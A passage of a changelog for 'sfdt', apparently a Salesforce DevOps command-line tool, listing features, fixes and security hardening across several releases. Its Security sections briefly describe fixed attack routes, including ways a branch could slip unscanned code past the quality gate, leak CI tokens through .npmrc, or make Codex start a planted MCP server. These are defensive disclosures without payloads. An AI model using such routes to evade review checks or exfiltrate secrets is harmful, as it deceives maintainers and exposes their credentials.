# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.34.0] - 2027-01-01

Ships with `@sfdt/flow-core` 0.17.3, `@sfdt/plugin` 0.34.0 and the Chrome extension 0.21.1. The VS Code extension
stays at 0.10.0.

### Added

- **Agentforce release step for `sfdt deploy --smart`** (G15): a delta with `AiAgentDefinition`,
  `AiAgentDefinitionVersion` or `AiAuthoringBundle` (API 68) is checked against the project's files and the
  target org before `sf` runs: a definition without a version, a version without its definition, an Agent
  Script version of an agent that is new in the target without its bundle (a warning when the agent is
  there and that version is not), a bundle without its version, a draft bundle with a new agent, an active
  version, a mix with `Bot` or `BotVersion`, an API version below 68, and an agent user (after the
  `replacements` of `sfdx-project.json`) that is not an active user of the target org. What could not be
  checked is listed as not checked, with the reason. `deployment.smart.agentChecks` is
  `block` (default, also for `--dry-run` and `sfdt retrofit`), `warn` or `off`. `--publish-agents` publishes
  the changed draft bundles and `--activate-agents` activates the highest deployed or published version of
  each agent, both after a successful real deploy; the MCP tool `sfdt_deploy` takes `publishAgents` and
  `activateAgents`. A failed publish or activation fails the run: the notification is `deploy-failure`, and
  the saved summary and the PR comment say that the deploy completed, that the metadata is in the org, and
  what was not published or activated. `--json` carries `agents`. `sfdt pull --agent <Name[#version]>` retrieves an agent with
  its versions and committed bundles. A delta without agent metadata runs as before.

- **Trace flags for an Apex class or trigger** (U124): `sfdt apex trace start --class <name>` or `--trigger <name>`,
  and the same on `trace stop` and in the MCP tool `sfdt_apex_trace` (`class`, `trigger`). Such a flag sets the log
  levels of that code; a user trace flag is still needed to get a log.

- **`sfdt apex run --debug-level` and `--category-level`** (U123, U166): both are passed to `sf apex run`, so the
  caller decides what the returned debug log holds. `--category-level` can be repeated; the two exclude each
  other. The MCP tool `sfdt_apex_run` takes `debugLevel` and `categoryLevels`. An active trace flag of the user
  wins over both.

- **`sfdt apex capture -- <command>`** (G21): runs a command under a user trace flag and saves the Apex debug logs
  that user produced meanwhile under `<logDir>/apex-capture/`, readable by the owner only, with a governor-limit
  summary. The flag sfdt created is deleted when the command ends, also when it fails and after Ctrl+C, `SIGTERM`,
  `SIGHUP` or `SIGQUIT`; an active flag of the user is used and left alone. The exit code is the command's, and
  with `--json` stdout holds only the envelope. `docs/USAGE.md` says when a flag can be left and how to delete it.
  There is no MCP tool for it. The agent plugin's confirmation hook asks about a `sfdt apex capture` that runs
  `sfdt deploy`, `rollback` or `release`. `docs/MCP.md` says how to add Certinia's `@certinia/apex-log-mcp` for
  log analysis; the plugin does not start it.

- **`sfdt data export` for a bulk data set** (U127): an operation in `bulk.json` can carry a `query`, and
  `sfdt data export <set>` writes its records as CSV to the operation's `file` through `sf data export bulk`.
  `--wait <minutes>` (default `data.bulk.waitMinutes`, 10) and the `wait` input of the MCP tool `sfdt_data_export`
  set how long each job may take. An export that does not finish in that time is an error that names the job,
  with exit code 1; sf writes to `<file>.partial`, which replaces the file only after a complete export. Tree
  data sets are exported as before.

- **Scratch orgs from a Dev Hub, an edition, a snapshot, another org's shape or a release** (U128, V15):
  `sfdt scratch create` and `sfdt scratch pool fill` take `--target-dev-hub`, `--edition`, `--snapshot`,
  `--source-org` and `--release` and pass them to `sf org create scratch`. Each defaults to a new key under
  `scratch` in `.sfdt/config.json` (`targetDevHub`, `edition`, `snapshot`, `sourceOrg`, `release`); a flag wins,
  and one of `--edition`, `--snapshot` and `--source-org` leaves the config values of all three out. With one
  of these three, a definition file that is not there is left out instead of failing the create.

- **`sfdt test --suite-names`, `--tests` and `--test-level` for the Apex runner** (U078): run named test suites,
  single methods (`Class.method`) or a whole-org level for one run. Configured `testConfig.suites` now run when
  no classes are configured; with both, the classes run and the run says that the suites were not used. Two of
  `--class-names`, `--suite-names` and `--tests` together, or one of them with a whole-org `--test-level`, are
  refused instead of one being dropped.
- **Coverage of the run against `testConfig.coverageThreshold`** (U081): `sfdt test` warns when the coverage of
  the run is below the threshold, and `--json` reports it as `coverage.threshold` and `coverage.belowThreshold`.
  The run does not fail on it.

- **`sfdt quality` prints a severity summary, stores its result and can fail on a threshold** (U088): the plain
  run prints the violations per severity and writes `logs/quality-latest.json` (with an archive copy and a row
  in the run history), which the dashboard and `sfdt_quality` read. `--severity-threshold <n>`, or the new config
  key `quality.severityThreshold` (off by default), makes the run exit 1 on a violation of that severity or
  worse, and when the scan did not run. `--severity-threshold 0` turns the threshold of the config off for
  one run. `--gate` keeps its own default and does not read the key.
- **`sfdt quality --rule-selector`, `--target` and `--config-file`** (U091), handed to `sf code-analyzer run`.
  A relative `--target` or `--config-file` is read from the working directory, also in a subfolder of the
  project. `--config-file` goes through the same safety check as `code-analyzer.yml`, and the relative paths
  inside it are read from the project root. The MCP tool `sfdt_quality` takes
  `ruleSelector` and `severityThreshold`.

### Deprecated

- **`scripts/ops/smoke.sh`**: `sfdt smoke` no longer runs it. The script still works when called directly and
  prints a notice on stderr; it will be removed in a later release. Call `sfdt smoke` instead.

### Changed

- **User trace flags go through `sf apex trace`** (U122, U165, V14, V19): `sfdt apex trace start`, `list` and
  `stop`, and the MCP tools on top of them, call `sf apex trace create`, `list` and `delete`. A Salesforce CLI that
  answers that the command does not exist (older than 2.153.5) gets the Tooling API calls used until now; any
  other failure is reported as it is. Output and JSON fields are the same, `startDate` and `expirationDate`
  included; the result of `trace start` also names its `logType`.

- **Installed packages are read with `sf package installed list`** (U118, V13): `sfdt packages list` and
  `sfdt packages compare`, and the MCP tools and dashboard on top of them, no longer send their own Tooling
  query. Rows, their order and the output are the same. Output of the Salesforce CLI that holds no list is an
  error, not an org without packages.

- **`sfdt quality` scans every package directory** (U091), not only the default source path. A package directory
  that does not exist is named and left out. A scan in which no engine ran, such as one with a rule selector
  that matches no rule, is SKIPPED and not a clean result. A Code Analyzer run that exits non-zero and wrote its
  results is read as a scan with violations; it was read as skipped.
- **`sfdt quality --test-hints` uses the PMD rule `ApexUnitTestClassShouldHaveRunRelevantTestsAnnotation`** of
  Code Analyzer (U090). sfdt's own scanner runs when Code Analyzer is not installed, its config is refused, the
  run fails, the engine of the rule did not run (an `UninstantiableEngineError` or `UnexpectedEngineError` in
  the result, for example when no Java is found) or it does not have the rule. The output says which one ran;
  `--json` adds `scanner` and `scannerNote` to the fields it had.
- **The ApexGuru check runs through Code Analyzer** (U089): `sf code-analyzer run --rule-selector apexguru
  --target-org <org>`, with a time limit of five minutes, in place of sfdt's own REST calls. The snapshot
  (`logs/apexguru-latest.json`), `--json`, `--apexguru`, `--skip-apexguru`, the limit of ten classes and "advisory,
  never changes the exit code" are as before. It needs Code Analyzer v5 to be installed and never installs it; a
  check that did not scan is `skipped`, never clean. A finding's `type` is now the name of the Code Analyzer rule,
  and the `degraded` list of classes that could not be analysed is gone: one run scans all the classes or none.
- **`sfdt smoke` runs the test engine of `sfdt test`** (U040) with `smokeTests.testClasses` and then checks
  `deployment.keyClasses`, in place of its own `sf apex run test` call in `scripts/ops/smoke.sh`. The `[PASS]`
  and `[FAIL]` lines, `--org`, `--dry-run`, `SFDT_SMOKE_TESTS`, the wait of 30 minutes for the tests and the
  exit codes are as before. A smoke run now also writes a result file to `logs/smoke/test-results/` and a row
  to the run history. It writes nothing to `logs/test-results/`, so it does not become the latest Apex test
  run of `sfdt pr comment`, the quality gate, the dashboard or the VS Code extension.
- **A smoke run that tested nothing says SKIPPED** (U039): with no smoke classes and no terminal, `sfdt smoke`
  printed "ALL PASSED". It now prints `SMOKE TESTS: SKIPPED` and records the run as skipped. The exit code is
  still 0, and the key-class check still runs and can fail.
- **`sfdt test` makes one `sf apex run test` call** (U077) instead of three concurrent batches whose results it
  merged. A run writes one result file and ends with the result as one line of JSON, as the whole-org run did.
  `sf` also writes its own files (JUnit XML, result and coverage JSON, the run id) to
  `logs/test-results/run_<timestamp>/`. A run in which no test passed or failed now fails for a whole-org level
  too. `SFDT_PARALLEL_DELAY` and `testConfig.parallelDelay` are no longer used.

- Updated `js-yaml` to 5. A `code-analyzer.yml` that uses `!!binary`, `!!set` or a list or object as a key is now
  refused as one that could not be read. Other files are read as before, also an empty one and merge keys (`<<`).

### Fixed

- **Chrome extension: links to Setup open in sandboxes and in Developer Edition, scratch, Trailhead, demo, patch and
  free orgs.** The links left out the partition of the address, so a sandbox led to
  `acme--uat.my.salesforce-setup.com` and not to `acme--uat.sandbox.my.salesforce-setup.com`, the address Salesforce
  gives it. This covers the Flows and Process Automation Settings tabs, the command palette and the quality results.
- **A class file name cannot replace the result of `sfdt quality`.** A name with a line break and a made-up result in
  it was read as the scan, here and in the dashboard, so the severity threshold passed.

## [0.33.0] - 2026-12-31

Ships with `@sfdt/flow-core` 0.17.3, `@sfdt/plugin` 0.33.0, the Chrome extension 0.21.0 and the VS Code
extension 0.10.0.

### Added

- **A git history of an org** (G10): `sfdt monitor backup --commit` records the backup on a branch of its own
  (`sfdt-backup/<org>`, or `--branch`) and lists what was added, changed and deleted since the last one.
  `--push` pushes the branch, never by force, and `--notify` sends the list to your notification channels, also
  when nothing changed (a channel needs `severityThreshold: "ok"` for that). A component that could not be
  listed or retrieved keeps its last recorded version. `sfdt ci init --type backup` writes the scheduled job for
  GitHub, GitLab, Azure DevOps and Bitbucket, and says what you must allow by hand for its push. The branch
  holds the org's configuration: everyone who can read the repository can read it.
- **`sfdt retrofit --pull-request`** (G10): pushes the retrofit commit on a branch of its own and opens a GitHub
  pull request into the current branch instead of deploying. A later run updates the open pull request. With
  `--include-deletions` the pull request also removes what the source org no longer has.
- **`sfdt compare --content`** (U025) also compares the content of the components both sides hold: each org's
  copy is retrieved into a temporary project, never into yours. A component is then `different`, or
  `not-compared` with the reason (profiles and permission sets, members kept inside their parent's file, folders,
  and what a retrieve did not return). The dashboard's Compare page has the same option, **Compare content**.
- **`sfdt drift --direction deploy`** (U023) shows what a deploy of the local source would change in the org,
  from `sf project deploy preview`. The default, `pull`, is unchanged. The MCP tool `sfdt_drift` takes
  `direction` as well.
- **`sfdt drift --fail-on-drift`** (U023) exits 1 when a component differs. Without it the exit code is as before.
- **`sfdt retrofit` names the local components the source org does not have** (U043), and
  `--include-deletions` removes them in the retrofit commit, so that the deploy carries the deletions. A
  component that was never in the source org looks like a deleted one, so the default only reports. Nothing is
  named for a type or folder that could not be listed, and a component whose absence the listing cannot prove is
  listed apart and never removed. The MCP tool `sfdt_retrofit` takes `includeDeletions`. A retrofit of a project
  that holds such components no longer ends with "source matches local source".
- **Chrome extension: sign-in for orgs that refuse the browser session** (U136, U147, U047). In an org with API
  Access Control the extension can sign in through an External Client App of that org (OAuth 2.0 with PKCE, no
  secret, no refresh token). The browser session stays first, and the token never leaves the background worker.
  The in-browser deploy and retrieve work through it. Off until you add an app in the options of the extension,
  which gets the `identity` permission for it.
- **Chrome extension: Show API Names says "layout not recognised"** (U138) when a record page has neither the
  field labels nor the header it looks for, where it used to show nothing.

### Changed

- **`sfdt pull` uses the source tracking of an org that has it** (U019), and so does the dashboard's delta pull.
  It retrieves what changed in the org since the project last retrieved or deployed, without listing an
  inventory, and the first line of the output says which way the pull went. It reads the preview of the org first:
  when a component changed on both sides, nothing is retrieved, and the pull names the files, says how to go on
  and exits 1. `--dry-run` shows the preview. The cache stays for an org without source tracking, for `--full`
  and for a project that sets `pullConfig.metadataTypes`.
- **A backup no longer loses content without a word when two batches write the same file differently**: it is
  `warn`, and a finding names the file.
- **Chrome extension: the in-browser deploy guards a production org** (U044). In an org that is not a sandbox,
  or that cannot be asked, Check Only starts on, the test level starts at `RunLocalTests`, and a deploy that
  changes the org needs the name of the org typed. A sandbox or scratch org behaves as before.
- **Chrome extension: "Deploy or Rollback…" in Flow Builder is now "Deploy or Deactivate…"** (U045). The action
  always deactivated the active version of the flow; only its name changes.

### Fixed

- **A pull stops before it overwrites or deletes changes that git reports as uncommitted** (U019). Before it retrieves, `sfdt pull` asks git about
  the files of the components it is about to retrieve or delete, and stops with their names when one holds
  uncommitted changes. A pull with the cache overwrote them, and the Salesforce CLI deletes the changed file of a
  component that was deleted in a source-tracked org without reporting a conflict. Git cannot tell for files it
  ignores, for files in a submodule and without a repository: a pull that would delete such a file stops, one that
  only overwrites it goes on.
- **`sfdt compare` with the local source, and the dashboard's compare, read every package directory** and not only
  the default source path. A component whose files are in more than one of them is listed as not compared.
- **`sfdt drift` works on an org without source tracking** (U024), such as production. The Salesforce CLI cannot
  say what changed there, and the command stopped with "drift is unknown". It now says that the org has no source
  tracking, retrieves what the local source holds into a temporary project and compares the files. The dashboard
  and the bridge run the same check.
- **A drift check never calls an org clean when a part was not compared** (U024). Such a result has the new status
  `incomplete`, and each component that was not compared is listed as **Not compared** with the reason. The
  dashboard, the VS Code Org Health tree, the bridge and the MCP tool show it as its own state. The VS Code tree
  showed "in sync" for every drift result, also one with drift or one that had failed; `sfdt drift --json`
  reported `in_sync` when the check left no result.
- **The drift result names the metadata type of each component** (U022), in `logs/drift-latest.json`, the
  dashboard and the bridge. It was `Unknown` for every component.
- **A comparison by names says so** (U025). `sfdt compare` prints that the content of the components in both was
  not compared, and `contentCompared` is in `logs/compare-latest.json` and in the bridge's answer. The dashboard's
  Compare page no longer compares content on every run, shows a component in both as **In both** rather than as
  modified, and no longer shows a component it could not retrieve as modified.
- **Cancel on the dashboard's Pull page keeps a delta pull from starting its retrieve** (U019). It ended only the
  display. A retrieve that has already started is ended only for an org without source tracking: ending the Salesforce
  CLI while it records the tracking can make it say that the org has no changes; the page says so. A pull in
  several batches starts no further one.
- **A pull no longer says "Nothing to pull" when the Salesforce CLI listed new or changed components but gave no file**
  (U019). It fails and points to `sfdt pull --full`.
- **Reports, dashboards, documents and email templates are in the org inventory** (U020, U028, U099). The org
  lists none of them without a folder, so `sfdt pull`, `sfdt compare`, `sfdt scan`, `sfdt retrofit` and
  `sfdt monitor backup` saw none. They are now listed folder by folder, a nested report folder under its whole path.
- **`sfdt scan` and `sfdt compare` list child types** (U099): `CustomField`, `ListView`, `WorkflowAlert` and the
  others the org names. `sfdt compare` no longer shows a child type as one-sided because only one side lists it.
- **`sfdt scan`, `sfdt compare`, `sfdt pull` and `sfdt monitor backup` say what the inventory did not cover**
  (U100): types that could not be listed, types the org cannot list, and folders that could not be listed.
  `sfdt compare` leaves such a type out instead of showing its members as one-sided (`notCompared`), a pull no
  longer calls the org up to date, and a backup that could not list a type or folder is `warn`, not `ok`.
- **`sfdt compare` marks standard and managed-package members that only one side has** (`origin` in
  `logs/compare-latest.json`), as far as the org says which they are.
- **`sfdt preflight` reads "org unreachable" from the error name the Salesforce CLI gives** (U036), not from
  English words in its message. An alias that is not signed in, a domain that does not resolve and an expired
  sign-in are the warning `Apex tests skipped — org unreachable`; every other failed test run is a failure, also
  when its text says "not found". With the installed CLI an alias that is not signed in was a failure before.
- **The dashboard's preflight dependency check works** (#205). Its query used a filter that Salesforce refuses, so it
  never found anything and showed "Standard type dependencies detected". It now lists the components that the
  manifest's Apex, flows, Lightning components, Visualforce and custom fields use and that are not in the manifest,
  as a reminder to make sure the target org has them. It says what it could not check.
- **Dependency checks take Salesforce's limit of 2,000 rows into account** (#203). `sfdt audit apex-unreferenced`
  and `sfdt field usage` could call a class or field unreferenced when its references were cut off. They now ask
  again for the ones they did not see, and report what stays unread as undecided or unknown. `sfdt dependencies`,
  the dashboard's dependency data and the Dependency Explorer say when a list is incomplete. All of them say that
  Salesforce leaves reports out of this data.
- **The warning about SFDX auth URLs in CI says when the stored token ends** (#203): after 30 days without use for
  the Salesforce CLI's default app, or after one use for an app with Refresh Token Rotation.
- **Chrome extension: demo, patch and free orgs are addressed on their own host** (U136). For
  `acme.demo.lightning.force.com` the extension called `acme.my.salesforce.com`, which is another org. It now
  calls `acme.demo.my.salesforce.com`, and likewise for `patch` and `free`.

### Removed

- **Chrome extension: the Firefox build** (U148). It was never published, and the bridge of `sfdt ui` never
  accepted a Firefox extension. Nothing changes in Chrome.

### Security

- Updated `js-yaml` to 4.3.3, without GHSA-2xrw-5p2q-h55j (high: a crafted YAML file can use up the memory and end
  the process). sfdt reads the `code-analyzer.yml` of a project with it.

## [0.32.1] - 2026-12-29

### Changed

- **Email notifications are stricter about addresses**, because `nodemailer` goes from 10 to 11. A notification now
  fails with an error when the sender is not a valid email address, or when no recipient is. If your SMTP user is
  not an email address (`apikey`, for example), set `from` on the channel. When only some of the recipients are
  valid, the mail goes to those, the others are skipped and sfdt does not report it, so check the `to` list for
  extra text around an address.
- Updated `ignore` to 7.0.18, `glob` to 15.0.16 and `ajv` to 8.21.0, and `@oclif/core` to 5.1.20 in `@sfdt/plugin`.

### Security

- Updated `minimatch` in the lockfile to versions without GHSA-p9q2-3w37-w9wr (medium: a crafted glob pattern can
  block the process).

## [0.32.0] - 2026-12-29

### Added

- **Spring '27 (API 69.0) in the API-version registry** (U101), from Salesforce's developer docs, so
  `sfdt versions --advise --target 69` has facts to work from. It covers POST requests to the Tooling API's
  `executeAnonymous`, the wider Symbol API (beta) and the retirement of Apex saved at API 9.0–19.0, which
  Salesforce enforces in Summer '28. LWC changes are not listed yet. No default changes before
  February 2027, when Spring '27 is due to be generally available.

### Changed

- **`sfdt versions --advise` without an org or `--target` uses the newest generally available API version**, not
  the newest one in the registry, which can be a release that is still in preview.

### Removed

- **The Chrome native messaging host and `sfdt extension install-host`** (V18, V22), deprecated since 0.30.0. Run
  `sfdt ui` in your Salesforce project instead: the extension connects to it on localhost. If an older version
  installed the host, `sfdt extension status` and `sfdt doctor` still find it and `sfdt extension uninstall-host`
  still removes it. `install-host` now ends with "unknown command" and exit code 1.
- **The `sf-lwc` and `sf-apex-review` agent skills** (V12), deprecated in 0.30.0. Use Salesforce's
  skills instead: `experience-lwc-generate` for `sf-lwc` and `platform-apex-generate` for
  `sf-apex-review`. Install them with `npx skills add forcedotcom/sf-skills` or, in Claude Code,
  `/plugin install salesforce-development@claude-plugins-official`. In an sfdt project, `sfdt review`
  reviews the branch's changes. The other eight skills stay, and `sfdt skills export` keeps its targets.
  A new export with `--target agents` takes the two skills out of the sfdt block in `AGENTS.md` and
  `llms.txt`. It does not delete folders that an older export wrote, and neither does `--target claude`,
  so an agent can still find the old skills there. To remove them, delete the folders `sf-lwc` and
  `sf-apex-review` in `.agents/skills/` and `.claude/skills/`. `--target pack` writes its `skills/`
  folder anew, so nothing stays there.

### Security

- **A comma in a path no longer hides a file from Code Analyzer.** `sf` splits its list of files at commas, so
  `sfdt quality --gate` and `sfdt review` could scan other files instead and report nothing. So
  could a path with `*`, `?` or a backslash: the gate now fails and names it, and the review names it and
  scans the rest.
- **A tag can no longer take the place of the base branch.** Git prefers a tag to a branch of the same name, so
  a tag named `origin/main` made `sfdt quality --gate --base origin/main` compare a branch with itself.
  `--base` now means a remote branch first. When a local branch and a tag have the same name and differ, or a
  short commit id is also the name of a branch or tag, the command stops and asks for the full name, such as
  `refs/tags/<name>`. This applies to the gate, `sfdt review`, `sfdt manifest`, `sfdt pr-description`,
  `sfdt deploy --smart` and the dashboard.
- **`sfdt quality --gate` fails when `replacements` in `sfdx-project.json` changed**, or a file an entry puts in
  place. `sf` applies them at deploy time, so a branch could deploy other code than the gate scanned. The gate also
  looks in `.sf/config.json`, which `sf` prefers. Review them, then pass the new `--allow-replacements`.
- **`sfdt quality --gate` fails when `registryCustomizations` in `sfdx-project.json` is new or changed.** With it a
  branch could make `sf` deploy a file such as `Evil.dat` as Apex, which Code Analyzer does not read as Apex. Review it,
  then pass the new `--allow-registry-customizations`.
- **`sfdt quality --gate` fails when `code-analyzer.yml` (or `.yaml`) is new, changed or deleted**, or the ESLint ignore file it
  names. A branch could list its own files under `ignores`, and the gate passed without a word about them. Review it, then
  pass the new `--allow-analyzer-config`.
- **`sfdt quality --gate` fails when two changed paths differ only in letter case**, such as `foo.cls` and `Foo.cls`. Code
  Analyzer scans only one of them, so on Linux the gate could pass on code nobody scanned. `sfdt review` names the paths and scans the rest.
- **A file name can no longer add entries to `package.xml` or `destructiveChanges.xml`.** `sfdt manifest`, `sfdt deploy --smart`,
  `sfdt release`, `sfdt compare` and the dashboard now write names as text. `package-no-overwrite.xml` is read the same way.
- **`sfdt pr comment` no longer posts a saved result that comes from git**, so a branch cannot commit a "passed" one. If your
  repository tracks the `logs` folder, take the results out with `git rm --cached` and add them to `.gitignore`. Results are not
  read through a link either, `sfdt quality --gate` removes the last one before it starts, and the numbers in a comment cannot
  hold HTML or a mention.
- **On a Mac, `sfdt quality --gate` scans a changed file whose folder is written differently in git**, such as `ſrc` for `src`, which
  the disk opens as the same folder.
- **On a Mac, `sfdt quality --gate`, `sfdt review` and the changes `sfdt deploy --smart` finds stop when git has the project folder
  under two such names**, such as `app` and `App`, and the deploy does so for a package directory too. Git lists one of them only, so
  changes were left out without a word.
- **The summary of `sfdt quality --gate` says when the baseline changed since the base**, because the violations in it do not count as new.
- **`sfdt release` does not take a tag named `main` for the `main` branch.** When both exist and differ, it stops.
- **PR comments of `sfdt pr comment` and `sfdt quality --gate` show text from the branch as code**, such as file names,
  rule messages and test names, so it cannot add a link, a mention or formatting.
- **AI commands with the `openai` provider no longer load the project's own Codex settings.** In a repository you trust in
  Codex, a branch could add an MCP server to `.codex/config.toml`, and Codex started it, also in the read-only sandbox.
  sfdt now marks the project as untrusted for its own runs. Your own Codex settings are not changed.
- **`sfdt docs generate` writes names into `mkdocs.yml` as text.** A crafted `projectName` could add settings such as
  `hooks`, which run Python code when you start MkDocs.
- **A branch can no longer choose its own base.** Without `--base`, `sfdt quality --gate` took `defaultBranch` from
  the config of the branch it checks. It now takes it from the default branch of `origin`. Where that branch is not
  known, as in some CI checkouts, the gate stops and asks for `--base`.

### Fixed

- `sfdt deploy` in a terminal saves what `sf` printed in the deploy history, also when the deploy failed. The entry of a
  successful deploy used to be empty, and a failed one had none, so `sfdt explain` had nothing to read. `sf` now shows
  its progress as plain lines there, as it already did for a validation. (#188)
- `sfdt explain` no longer takes the summary of the last smart deploy, or a history entry without output, for a deploy
  log. (#188)
- After Ctrl-C during `sfdt deploy` in a terminal, sfdt waits for `sf`, saves the deploy history and says that the
  deployment can go on in the org. (#188)
- `sfdt pull`, `sfdt retrofit` and the dashboard's delta pull run their batches one at a time against a source-tracked org. Side by side, the `sf` processes could damage the project's source tracking files, after which every retrieve failed. The error now says how to repair them, without the whole `sf` command line. (#122)
- `sfdt pull` ends with exit code 1 when a batch failed, and `sfdt retrofit` stops before it commits or deploys. Both used to report success, and the retrofit deployed the part it had. (#122)
- `sfdt pull`, `sfdt retrofit` and the dashboard's delta pull no longer drop the other parts of a workflow, sharing rules, matching rules or similar shared file when only one part is retrieved. With `--manifest`, list the parent yourself. (#126)
- `sfdt retrofit --no-commit` refuses to run on uncommitted metadata changes, like the default mode. It used to overwrite edited labels and workflows without a warning. It also stops when git cannot say whether there are changes, for example outside a git repository. (#127)
- **The `openai` provider works without a terminal.** sfdt started the Codex chat, which stops with "stdin is not a
  terminal" when its answer is captured, as in the dashboard, `sfdt pr-description` and `sfdt changelog generate`. sfdt now
  uses `codex exec`. `sfdt review` and `sfdt test` print the answer when it is complete and no longer open a chat.

## [0.31.0] - 2026-12-29

Ships with `@sfdt/plugin` 0.31.0 and the VS Code extension 0.9.0. `@sfdt/flow-core` (0.17.1), the Chrome
extension (0.19.0) and the bridge protocol (1.5) do not change.

**If you run `sfdt release` at a terminal on 0.30.0 or 0.30.1, upgrade:** it stops there with an error at
its first menu (#169).

**Before you upgrade:**

- `sfdt deploy --smart` now asks the target org who last changed each member and warns when the org copy
  changed. Set `deployment.smart.overwriteGuard` to `"off"` to skip those calls.
- `sfdt review` exits 1 where it used to exit 0 without an answer, for example on an unknown `--base` or
  when the AI provider fails, and sends only files in your package directories to the AI provider.
- Code Analyzer no longer runs when the project's `code-analyzer.yml` has a setting not known to be safe,
  such as `eslint_config_file` or `custom_rulesets`; `sfdt quality --gate` then fails. If you trust the
  repository, set `SFDT_ALLOW_UNSAFE_CONFIG=1`.
- When your `logs` folder is a link that leads out of the project, sfdt no longer writes logs there,
  and `sfdt test`, `sfdt drift` and `sfdt rollback` stop with an error before they start.
- `sfdt quality --gate` fails when a link or a submodule in a package directory changed, or a change is
  behind such a link and not scanned under its own name, because Code Analyzer does not scan what is behind it. Commit the files themselves instead.
- `sfdt quality --gate` scans every file of a package directory that is new in `sfdx-project.json` since the base,
  so violations already in that folder count as new until you update the baseline.
- `sfdt skills export` stops with an error when `AGENTS.md` or another file it writes is a link that leads out
  of the project. Links inside the project work as before.
- `sfdt explain` with no file reads the latest deploy log only, no longer the newest log of any kind.

### Security

- **Code Analyzer does not run code from the repository it scans.** Code Analyzer loads
  `code-analyzer.yml` from the project folder, and settings such as `eslint_config_file` and
  `python_command` start code from it. So `sfdt quality --gate` in 0.30.1 and earlier could run code
  from a branch you only wanted to check, and a PMD ruleset (`custom_rulesets`) could send environment
  variables to a server. `sfdt quality`, its gate, the dashboard and `sfdt review` now
  read that file first and do not start Code Analyzer when it has a setting not known to be safe; they
  name the setting. Rule overrides, ignores, suppressions and custom regex rules work as before.
- **The API key and header values of the `http` AI provider are removed from its error text**, for every
  command and the dashboard, when the endpoint repeats them in an error.
- **`sfdt pull`, the dashboard and the overwrite guard refuse a linked `.sfdt/cache` folder or database**,
  and a `.sfdt` link that leads outside the project, so
  a link committed in a repository cannot make sfdt write into another database.
- **Code Analyzer does not load packages from the project's `node_modules` either.** Its ESLint
  rules and parser loaded packages such as `react`, `eslint-import-resolver-node` and the one a
  `browserslist` entry in `package.json` names, also without a `code-analyzer.yml`, so a package committed in
  a branch could run code during `sfdt quality --gate`, and a broken `browserslist` entry hid every violation
  in JavaScript files. sfdt now lets ESLint load code from the installation of Code Analyzer only, and names
  the React version and the browsers itself. The results stay the same, except in a project that sets `eslint_ignore_file`: there `eslint-disable` comments have no effect.
- **sfdt does not write its own files through a link in the repository.** A link committed as, for example,
  `logs/quality-gate-latest.json` made `sfdt quality --gate` overwrite the file it leads to. The logs,
  results, run history and ledger in the log folder, the files in `.sfdt` and the pages of `sfdt docs generate`
  are now refused when they are a link or when a linked folder leads out of the project. The dashboard's
  Compare and its delete button for test runs do the same, and AI prompts and the MCP tools do not
  read logs behind such links.
- **A link or a submodule can no longer hide Apex from `sfdt quality --gate`.** A branch could put a class in
  a text file outside the package directories and replace the class with a link to it. Code Analyzer reports
  nothing for a link, so the gate passed, in 0.30.1 and earlier too. The gate now fails and names it. A
  folder that a branch adds to `sfdx-project.json` is now scanned in full: a class added to it by an earlier
  change was never scanned.
- **A repository can no longer read environment variables through `sf`.** `sf` looks for a newer version of
  itself, at the registry an `.npmrc` in the project names, and that file can put environment variables such as
  a CI token into the address. So `sfdt quality --gate` on a branch with such a file could send them to a
  server. sfdt now turns that check off (`SF_SKIP_NEW_VERSION_CHECK`) for every program it starts, and so do the
  GitHub Action and the templates of `sfdt ci init`; to update a pipeline you
  already have, run it again with `--force`, which replaces your own edits. `sf`
  commands you run yourself still do it. The templates start sfdt with `npx`, which also reads a project's
  `.npmrc`: do not give secrets to pipelines that run code you do not trust.
- **`sfdt skills export` does not write through links that lead out of the project.** With `--target pack` it
  could also empty a folder outside it. A folder you name with `--out` can be a link.
- **git does not take a folder with the files of a bare repository for a repository.** When the sfdt project
  is a subfolder of the clone, such files in it could name a command that `sfdt preflight` and other
  commands then ran. sfdt sets git's `safe.bareRepository=explicit` for every program it starts (git 2.38
  or later).
- **On Windows, sfdt finds `sf`, `git` and the other tools on `PATH` only.** A `sf.cmd` or `git.exe` in the
  project folder was started instead of the real tool.
- **`sfdt explain` and `sfdt review` show terminal control characters** in a deploy result or a review as
  text and do not send them to the terminal. (A review that the AI tool itself prints is not changed.)

### Added

- **Overwrite guard for smart deploys** (G09). Before `sfdt deploy --smart` deploys, it compares
  each changed or deleted member's last-modified date and user in the target org with the last
  recorded sync, and warns (`deployment.smart.overwriteGuard: "warn"`, the default) or stops
  (`"block"`) when the org copy changed. Members it cannot compare are reported as unverified;
  `block` stops on those too. New flag `--overwrite-guard off|warn|block`. A successful smart
  deploy now records the org's date and user for the members it deployed in
  `.sfdt/cache/<org>.db`, next to what `sfdt pull` records; with the guard `off` it records nothing.
  The check makes one read-only `sf org list metadata` call per type it compares (per folder for
  reports, dashboards, documents and email templates; an object adds the types of its children),
  each stopped after 120 seconds, and the same calls again after the deploy to record it. A member is deployed as new only when a
  complete listing of its type does not have it and there is no recorded sync: a recorded member
  the org no longer lists counts as changed, and a member missing from a listing that is not known
  to be complete (standard fields and objects, child types, types with built-in members) is
  unverified. The fields and other children an object takes along, and each label of a labels file,
  are compared and recorded as well. What a deploy takes from the project is read with Salesforce's
  own library (`@salesforce/source-deploy-retrieve`) and the project's `.forceignore`, the way
  `sf project deploy start` reads it: a child in a subfolder or behind a symlink is compared, a file
  `.forceignore` leaves out is neither compared nor recorded, and a member the library does not find,
  or source it cannot read, is unverified. A labels file or an object that cannot be read in full in
  one package directory is unverified even when another directory holds a readable one. The files of
  a permission set split up with the `decomposePermissionSet` source behavior option are compared
  through the permission set, as `sf` sends them. A validation records nothing.

### Removed

- **The bash scripts that the JavaScript engine replaced in 0.30.0** (X1: V02, V06):
  `scripts/core/generate-release-manifest.sh`, `scripts/lib/metadata-parser.sh` and
  `scripts/lib/git-utils.sh`. No command ran them any more. `sfdt release` and the MCP tool
  `sfdt_release` keep every flag, output and file name. The variables that only these scripts read are
  gone too: sfdt no longer sets `SFDT_PACKAGE_DIRS` for its shell scripts, and `SFDT_PACKAGE_TARGET`
  and `SFDT_RELEASE_NAME` have no effect.

### Changed

- **`sfdt explain` with no file reads the latest deploy log** (U065). The default (and `--latest`)
